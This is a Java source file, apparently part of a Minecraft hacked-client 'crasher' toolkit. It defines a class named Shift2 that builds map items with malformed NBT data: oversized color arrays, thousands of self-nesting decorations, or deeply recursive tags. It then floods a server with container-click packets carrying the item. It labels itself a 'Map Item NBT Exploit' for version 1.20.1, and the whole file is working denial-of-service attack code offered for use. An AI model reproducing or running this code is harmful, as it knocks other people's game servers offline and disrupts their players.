package us.whitedev.crashers.impl;

import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import java.util.List;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.nbt.ListTag;
import net.minecraft.network.protocol.game.ServerboundContainerClickPacket;
import net.minecraft.world.inventory.ClickType;
import net.minecraft.world.item.ItemStack;
import net.minecraft.world.item.Items;
import org.jetbrains.annotations.NotNull;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

public class Shift2
implements Crasher {
    private static final String METHOD_NAME = "Shift2";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int mapSize = Integer.parseInt(args[3]);
        String mode = args[4].toLowerCase();
        this.setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? this.getName() : "******"), true);
        ItemStack mapStack = switch (mode) {
            case "color" -> this.createColorMap(mapSize);
            case "deco" -> this.createDecorationMap(mapSize);
            default -> this.createRecursiveMap(mapSize);
        };
        for (int i = 0; i < packets; ++i) {
            PacketHelper.send(new ServerboundContainerClickPacket(0, 0, 0, 0, ClickType.QUICK_MOVE, mapStack, new Int2ObjectOpenHashMap<ItemStack>()));
        }
        this.setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    @NotNull
    private ItemStack createColorMap(int size) {
        ItemStack map = new ItemStack(Items.FILLED_MAP);
        CompoundTag tag = new CompoundTag();
        CompoundTag mapData = new CompoundTag();
        byte[] colors = new byte[Math.min(size, 0x200000)];
        for (int i = 0; i < colors.length; ++i) {
            colors[i] = (byte)(i % 256);
        }
        mapData.putByteArray("colors", colors);
        mapData.putInt("xCenter", Integer.MAX_VALUE);
        mapData.putInt("zCenter", Integer.MAX_VALUE);
        tag.put("map", mapData);
        map.setTag(tag);
        return map;
    }

    @NotNull
    private ItemStack createDecorationMap(int count) {
        ItemStack map = new ItemStack(Items.FILLED_MAP);
        CompoundTag tag = new CompoundTag();
        CompoundTag mapData = new CompoundTag();
        ListTag decorations = new ListTag();
        for (int i = 0; i < count; ++i) {
            final CompoundTag deco = new CompoundTag();
            deco.putString("id", "marker_" + i);
            deco.putString("type", "frame");
            deco.putDouble("x", Double.MAX_VALUE);
            deco.putDouble("z", Double.MAX_VALUE);
            deco.put("children", new ListTag(){
                {
                    this.add(deco.copy());
                }
            });
            decorations.add(deco);
        }
        mapData.put("decorations", decorations);
        tag.put("map", mapData);
        map.setTag(tag);
        return map;
    }

    @NotNull
    private ItemStack createRecursiveMap(int depth) {
        ItemStack map = new ItemStack(Items.FILLED_MAP);
        CompoundTag current = map.getOrCreateTag();
        for (int i = 0; i < depth; ++i) {
            CompoundTag newLevel = new CompoundTag();
            newLevel.put("nested", current.copy());
            current = newLevel;
        }
        map.getOrCreateTag().put("RecursiveData", current);
        return map;
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return this.enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Packets", OptionType.INTEGER), new OptionUtil("Size", OptionType.INTEGER), new OptionUtil("Mode", OptionType.LIST, new String[]{"color", "deco", "recursive"}));
    }

    @Override
    public String getArgsUsage() {
        return "packets[1000], size[1], mode[deco]";
    }

    @Override
    public String getDescription() {
        return "Map Item NBT Exploit [1.20.1]";
    }
}
